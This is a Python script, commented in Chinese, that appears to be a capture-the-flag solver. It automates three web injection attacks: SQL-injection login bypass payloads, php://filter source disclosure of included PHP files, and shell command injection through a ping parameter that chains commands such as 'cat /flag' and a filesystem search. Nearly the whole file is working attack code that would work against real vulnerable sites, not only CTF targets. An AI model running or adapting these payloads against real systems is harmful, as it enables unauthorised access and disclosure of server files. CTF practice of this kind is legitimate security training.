#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_classic_inject.py —— 经典 Web 注入三件套（统一原语：可控输入落进解释器字符串）

归约
----
SQLi 万能密码 / php://filter 读源码 / ping 命令注入，看似三题，实为一个原语：
    用户可控值被拼进某个解释器的「字符串」里 → 闭合/分隔/换通道即可改变语义。
区别只在解释器是谁：
    sqli   → SQL        ：闭合引号 + 恒真 + 注释尾，改 WHERE 语义
    filter → PHP include：include 会执行 PHP，注释/变量不 echo → 换成「当文本读」的通道
    cmd    → shell      ：分隔符追加第二条命令

用法
----
  # SQL 万能密码（登录框，报错回显）
  python web_classic_inject.py --url http://T/check.php --mode sqli --param username --extra password=x
  # 读被包含文件的源码（?file=xxx 只 echo 提示、不显示 flag）
  python web_classic_inject.py --url http://T/ --mode filter --param file --resource flag.php
  # ping 型命令注入（POST target，<pre> 回显）
  python web_classic_inject.py --url http://T/ --mode cmd --param target --cmd "cat /flag"
  python web_classic_inject.py --url http://T/ --mode cmd --param target --probe   # 只探分隔符

所有模式：命中 flag 格式即停，输出多前缀提取，不做字典爆破。
"""
import argparse
import base64
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r'(CTF2\{[^}]*\}|DASCTF\{[^}]*\}|flag\{[^}]*\}|FLAG\{[^}]*\})', re.I)
B64_RE = re.compile(r'[A-Za-z0-9+/]{20,}={0,2}')


def request(url, param, value, method="GET", extra=None, timeout=15):
    data = dict(extra or {})
    data[param] = value
    if method.upper() == "GET":
        full = url + ("&" if "?" in url else "?") + urllib.parse.urlencode(data)
        body = None
    else:
        full = url
        body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(full, data=body, headers={"User-Agent": "ctf-tool/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def find_flag(text):
    m = FLAG_RE.search(text)
    return m.group(1) if m else None


def mode_sqli(a):
    """字符型 SQL 注入：闭合引号 + 恒真 + 注释尾。先用单引号确认语句形状。"""
    # 基线 + 报错确认（可证伪「不是注入面」）
    base = request(a.url, a.param, "admin", a.method, a.extra, a.timeout)
    probe = request(a.url, a.param, "admin'", a.method, a.extra, a.timeout)
    shaped = bool(re.search(r'SQL syntax|mysql|MariaDB|SQLite|near\s', probe, re.I))
    print("[*] 基线 size=%d | 单引号探针含SQL报错=%s（报错即语句形状图）" % (len(base), shaped))
    cands = [
        "' or 1=1#", "' or 1=1-- -", "admin' or '1'='1#", "' or '1'='1",
        "' or 1=1/*", "1' or '1'='1'#",
    ]
    for c in cands:
        t = request(a.url, a.param, c, a.method, a.extra, a.timeout)
        f = find_flag(t)
        print("    %-24s -> %s" % (c, f or re.sub(r'\s+', ' ', t)[-70:]))
        if f:
            print("\n=== FLAG ===\n%s" % f)
            return 0
    return 1


def mode_filter(a):
    """php://filter 把被包含文件当文本读，绕过「只 echo 不显示变量/注释」。"""
    payload = "php://filter/read=convert.base64-encode/resource=" + a.resource
    t = request(a.url, a.param, payload, a.method, a.extra, a.timeout)
    print("[*] filter 响应 size=%d" % len(t))
    for b in B64_RE.findall(t):
        try:
            src = base64.b64decode(b).decode("utf-8", "replace")
        except Exception:
            continue
        f = find_flag(src)
        print("    解码源码片段:", src[:160].replace("\n", " "))
        if f:
            print("\n=== FLAG ===\n%s" % f)
            return 0
        # 源码里可能有被拆分的 flag 变量，也打印出来供人工判断
    print("[!] 未在源码里直接命中 flag 格式；上方源码可能含需拼接的变量。")
    return 1


def mode_cmd(a):
    """命令注入：分隔符追加。--probe 只做无害 echo 探分隔符。"""
    pref = a.prefix or "127.0.0.1"
    if a.probe:
        print("[*] 分隔符探针（无害 echo，确认零过滤）：")
        for sep in [";", "&&", "|", "\n"]:
            t = request(a.url, a.param, pref + sep + " echo CTFPROBE44", a.method, a.extra, a.timeout)
            print("    %-4s -> 含PROBE=%s" % (repr(sep), "CTFPROBE44" in t))
        return 0
    cmd = a.cmd or "cat /flag"
    # 先列目录定位（不猜路径），再读
    if a.locate:
        listing = request(a.url, a.param, pref + "; " + a.locate, a.method, a.extra, a.timeout)
        lines = [l for l in listing.splitlines()
                 if not re.search(r'PING |bytes from|packets transmitted|round-trip|^---', l)]
        print("[*] 定位输出（已滤 ping 噪音）:\n    " + "\n    ".join(lines[:40]))
    t = request(a.url, a.param, pref + "; " + cmd, a.method, a.extra, a.timeout)
    f = find_flag(t)
    print("[*] 命令回显尾部:", repr(t[-160:]))
    if f:
        print("\n=== FLAG ===\n%s" % f)
        return 0
    return 1


def main():
    ap = argparse.ArgumentParser(description="经典 Web 注入三件套（统一原语）")
    ap.add_argument("--url", required=True)
    ap.add_argument("--mode", required=True, choices=["sqli", "filter", "cmd"])
    ap.add_argument("--param", required=True, help="可控参数名")
    ap.add_argument("--method", default="GET", choices=["GET", "POST"])
    ap.add_argument("--extra", nargs="*", default=[], help="额外参数 k=v（如 password=x）")
    ap.add_argument("--timeout", type=int, default=15)
    # sqli 无需专属参数
    ap.add_argument("--resource", default="flag.php", help="filter 模式：要读的文件")
    ap.add_argument("--cmd", help="cmd 模式：要执行的命令")
    ap.add_argument("--prefix", default="127.0.0.1", help="cmd 模式：ping 前缀")
    ap.add_argument("--locate", default="ls -la /; find / -maxdepth 2 -iname '*flag*' 2>/dev/null",
                    help="cmd 模式：读 flag 前先跑的定位命令；空串跳过")
    ap.add_argument("--probe", action="store_true", help="cmd 模式：只探分隔符")
    a = ap.parse_args()
    extra = {}
    for kv in a.extra:
        if "=" in kv:
            k, v = kv.split("=", 1)
            extra[k] = v
    a.extra = extra
    return {"sqli": mode_sqli, "filter": mode_filter, "cmd": mode_cmd}[a.mode](a)


if __name__ == "__main__":
    sys.exit(main())
